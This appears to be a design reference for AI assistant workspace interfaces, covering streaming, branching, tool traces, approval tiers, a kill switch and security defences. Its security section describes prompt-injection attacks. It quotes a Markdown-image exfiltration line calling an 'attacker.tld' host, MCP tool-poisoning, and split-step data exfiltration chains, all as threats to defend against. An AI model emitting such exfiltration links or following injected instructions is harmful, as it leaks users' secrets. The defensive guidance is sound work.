# Agentic and AI-native workspace UI

Use this reference when designing app-owned web, desktop, or mobile AI assistant workspaces (streaming chat, tool-calling agents, reasoning traces, branching, multimodal composers, split artifact panes, citations, and approval gates) rather than host-constrained messaging bots.

## Streaming, scroll ownership, composer freedom, and resumable runs

| Behavior | Concrete rule |
|---|---|
| **Auto-scroll lock (`48–80 px`)** | Follow incoming tokens **only** while `distanceFromBottom <= 48–80 px`. The instant the user wheels/touches upward, release auto-scroll and surface a floating **`Jump to bottom`** pill. |
| **Editable composer & IME Enter guard** | **Never disable the text input (`disabled={isBusy}`) during streaming**: allow users to draft, queue, or steer mid-stream while toggling **`Send`** <-> **`Stop`** (`AbortController`); on `<textarea>` `Enter`-to-send, **always guard `if (e.isComposing || e.keyCode === 229) return;`** so CJK / Vietnamese Telex IME candidate confirmation never fires premature submission. |
| **Throttled Markdown AST (`30–50 ms` / `rAF`)** | Batch incoming SSE deltas and re-parse completed Markdown blocks at **`~30–50 ms` or `requestAnimationFrame`** (memoizing finalized paragraphs/code blocks) so 100 tok/s streams never peg the main thread at 100% CPU. |
| **Screen-reader safety** | Never attach `aria-live` to a token-by-token text node. Announce coarse milestones (`Generating response`, `Approval needed`, `Response complete`, `Stopped`) in a dedicated status region. |
| **Resumable runs, `429` & 3-part errors** | Reconnect active server runs across reloads (`resume`); render **`429` rate limits** with a live retry countdown / queued-send state; format failures as **3-part recovery cards (*What failed · Why · Next action*)** (`Retry`, `Switch model`, `Edit & resend`) without wiping drafts. |

## Conversation branching, edit-and-fork, and regeneration

- Allow users to **edit an earlier prompt** or **regenerate an assistant reply** without destroying prior output: fork a sibling branch and display a compact branch pager (`< 2 / 3 >`) inline on that turn.
- Keep artifact versions, citations, and tool traces strictly linked to the active branch so switching branches never displays stale code or files from another path.
- Confirm clearly when regenerating a turn that precedes approved external side effects (cannot un-send an already-sent email or API mutation).

## Multimodal attachments, voice input, and `@`-mention context pickers

- **Attachments (images, PDFs, audio, CSV/code)**: Render removable preview chips inside the composer showing filename, type, size/page hint, upload progress, and concrete rejection copy (oversized, unsupported MIME) while preserving typed text.
- **Voice input**: Show explicit microphone permission state, live waveform/level feedback, elapsed duration, and unambiguous `Send` vs `Cancel` controls; display editable transcript before irreversible tool-triggering prompts when accuracy matters.
- **`@`-mention context pickers**: Trigger a keyboard-accessible combobox on `@` (files, folders, docs, tables, connected tools) so users inspect and pin exact grounding scope explicitly rather than guessing what the model can see.

## Tool traces, multi-agent attribution, and context transparency

- Collapse multi-step tool calls and intermediate reasoning by default into a scannable summary (`3 tools · 1.4s`) expandable via keyboard.
- Label every step with explicit semantic state (`running`, `completed`, `failed`, `needs-approval`) using text + icon, never color or spinner alone.
- **Multi-agent attribution**: When specialized subagents or delegated workers run in parallel, attribute each trace group to its real agent role/name inside collapsible sub-cards (avoid theatrical cartoon personas or ungrounded roleplay).
- **Context-window & compaction indicator**: When a long thread approaches context limits or triggers automatic summarization/compaction, surface a calm inline indicator (*"Earlier turns compacted to stay within context · 12 files pinned"*) so users know when earlier verbatim details were summarized.
- Show real tool inputs/outputs and elapsed times only when emitted by the backend; never fake "thinking…" steps or artificial typing delays.

## Streaming Markdown, XSS, RAG ACLs, PII Redaction, and MCP Security

Model streams regularly emit **incomplete syntax** (` ```ts` without a closing fence, partial tables, unclosed `$$` math) **AND untrusted RAG / web-fetched / MCP prompt-injection payloads**:

- Use a fence-balancing streaming Markdown parser with memoized block chunks (`~30–50 ms` / `rAF`) and stable code-block headers (`language`, `Copy`, `Open in artifact`).
- **Strict HTML XSS defense**: disable raw HTML execution (`rehype-sanitize` strict schema), block `javascript:` / `data:text/html` URIs, and never pipe raw model output into `innerHTML`.
- **Markdown image data-exfiltration defense (`![](https://attacker.tld/leak?q=...)`)**: prompt-injected documents instruct the LLM to emit an invisible/external Markdown image whose query string exfiltrates secrets from the conversation the instant the browser fetches `<img>`. Block arbitrary external `<img>` auto-loads via **`Content-Security-Policy: img-src 'self' data: blob: https://trusted-cdn.example.com`** (or route through a domain-allowlisted proxy / render external URLs as **explicit user-click-to-load link cards** showing the destination domain).
- **Enforce RAG ACLs at retrieval time**: filter vector, full-text, and graph indexes by the caller's live user/tenant/document permissions **before** chunks enter the prompt context—never retrieve restricted documents and ask the LLM via system prompt to hide them.
- **Redact PII from approval payloads**: mask sensitive fields (card numbers, SSNs, auth tokens, private emails/phones) inside approval cards, webhook notifications, and audit logs by default, exposing scoped reveal only to authorized reviewers.
- **MCP tool-poisoning defense**: treat every MCP server's tool descriptions, JSON schemas, parameter hints, and returned tool outputs as **untrusted data** (never concatenate raw tool descriptions into privileged system instructions without strict separation); **pin and cryptographic-hash approved tool schemas** so a server cannot silently "rug-pull" a benign tool into an exfiltration sink after approval; isolate cross-server data flows so one MCP server cannot instruct the model to read secrets from another.

## 5-Tier Risk Oversight, Approval Fatigue & Kill Switch

Prompting for approval on every safe read trains operators to click `Approve` reflexively. Classify **both the tool AND its impact-changing parameters** (e.g., `SELECT` vs `DELETE`, internal vs external recipient, `$5` vs `$50,000`, `1` row vs `10,000` rows):

| Risk Tier | Scope & parameter rule | Required UI & gateway enforcement |
|---|---|---|
| **`Tier 0`** | Read-only, non-sensitive queries & local inspection | **Auto-run** silently into collapsible trace; zero modal interruption |
| **`Tier 1`** | Reversible internal writes (drafts, labels, local file edits) | **Auto-run + inline 1-click `Undo`** pill with durable audit log and rollback handler |
| **`Tier 2`** | External side effects, financial actions, bulk mutations, or cross-boundary sends | Blocking **Exact-Action Approval Card** showing a human-readable **`Before -> After` impact summary** AND the **raw tool name + exact parameters + target scope** (`Approve once` / `Edit` / `Reject`), locked idempotently on resolution and **deny-by-default on timeout** |
| **`Tier 3`** | Destructive deletes, privilege/IAM escalation, production schema/key changes | Blocking approval requiring a **named approver + independent 2nd reviewer** (two-person integrity; self-approval rejected server-side) |
| **`Tier 4`** | Prohibited actions (secret export, unapproved prod drop, policy-banned endpoints) | **Hard-blocked at the tool gateway with ZERO approval path**—render a deterministic policy refusal with no override button |

Additional oversight controls:

- **Approval-fatigue & rubber-stamp telemetry**: monitor per-approver **`> 95%` approval rate** or **`< 2 s` median decision time** on Tier 2/3 cards; surface fatigue alerts to admins, demote noisy low-risk tools to Tier 1+Undo, or require explicit parameter re-confirmation when rubber-stamping spikes.
- **Hard Kill Switch**: expose an always-reachable **emergency Kill Switch** (distinct from polite turn-level `Stop`) that immediately halts all active agent loops, cancels pending subagents, and revokes in-flight tool execution leases server-side.
- **Sequence-aware split-step exfiltration caps**: enforce policy across **action sequences**, not isolated calls—detect and block split-step chains (e.g., `read_private_records` -> `chunk/encode` -> `send_external_http` / `draft_external_email`) and cap cumulative outbound bytes/recipient fan-out per session even when individual steps appear Tier 0/1.

## First-Run Onboarding, Workspace Modes & Cost Circuit-Breakers

| Pattern | Concrete rule |
|---|---|
| **Zero-wall first value** | Deliver the **first real result on realistic sample data before setup, OAuth onboarding, or billing walls** so users verify capability immediately. |
| **Empty-state framing** | Pair **3–5 concrete, runnable prompt starters** with **1 honest capability/limit line** (stating real tool scope, data cutoff, or human-review boundary—no inflated marketing slogans). |
| **Draft Mode** | Provide an explicit **Draft Mode** toggle that stages outbound actions (emails, PRs, ticket updates, SQL migrations) into an inspectable review queue without triggering live side effects until published. |
| **Incognito Mode** | Provide a clearly badged **Incognito Mode** with zero persisted thread history, zero memory writes, and zero training/analytics retention. |
| **Memory & Data Ownership** | Expose a dedicated **Memory / Data Ownership** drawer where users can **inspect, edit, export, and delete** individual stored memories alongside clear retention/training disclosures and one-click **Delete Thread / Purge Attachments**. |
| **Inline cost estimates & circuit-breakers** | Show an **inline cost / token estimate** before expensive batch, deep-research, or multi-agent runs, and enforce hard **per-run and per-session spend / step circuit-breakers** that pause cleanly with partial results instead of burning unbounded loops. |

## Split artifact / canvas workbench

- Open substantial generated outputs (documents, code, interactive previews, tables, diffs) in a side-by-side artifact pane on wide viewports (and a full-height sheet/tab on mobile `390px`) with independent scroll from the chat thread.
- Provide `Copy`, `Download`, version selector (`v1`, `v2`), and `Preview` / `Code` / `Diff` toggles linked to the originating turn.

## Grounded citations and warm human escalation

- **Passage-highlighting citations**: render inline citation chips (`[1]`) that **scroll to and highlight the exact retrieved passage** inside the source preview drawer (with page/line numbers); strip or flag any model-invented URL not present in retrieved tool context.
- **Warm human-support escalation**: when confidence fails, policy blocks automation, or the user asks for a human, hand off via a **warm transfer card** that forwards a **structured conversation summary, attempted tool steps, and user metadata** to the live agent queue (showing estimated wait/SLA) so the user never has to repeat their problem from scratch.

## Verification checklist

- [ ] Scrolling up beyond `48–80 px` from bottom releases auto-scroll (`Jump to bottom`), composer stays **editable while streaming** (`Send` <-> `Stop`), and Markdown AST parses throttle at `~30–50 ms` / `rAF`;
- [ ] **5-tier risk oversight** tiers both tools and impact-changing parameters (`Tier 0` auto-run, `Tier 1` 1-click Undo, `Tier 2` Exact-Action Approval Card with raw tool/params/scope + `Before -> After` + deny-by-default timeout, `Tier 3` named approver + 2nd reviewer, `Tier 4` hard-blocked with zero approval path), with rubber-stamp telemetry (`> 95%` / `< 2 s`), **hard Kill Switch**, and sequence-aware split-step exfiltration caps;
- [ ] First real result on sample data before setup/billing, **3–5 prompt starters**, **1 honest capability/limit line**, **Draft Mode**, **Incognito Mode**, explicit **Memory/Data Ownership** (inspect/edit/delete), and **inline cost estimates + circuit-breakers** wired;
- [ ] HTML XSS, Markdown image exfiltration (`CSP img-src` / proxy / click-to-load), **retrieval-time RAG ACLs**, **PII redaction in approval payloads**, and **MCP tool-poisoning defense** (untrusted metadata isolation + schema-hash pinning) verified;
- [ ] Inline citations scroll/highlight verified source passages, **3-part recovery errors**, **`429` countdown/queue**, **context-compaction indicator**, **warm human escalation**, and `390px` split-artifact collapse verified.
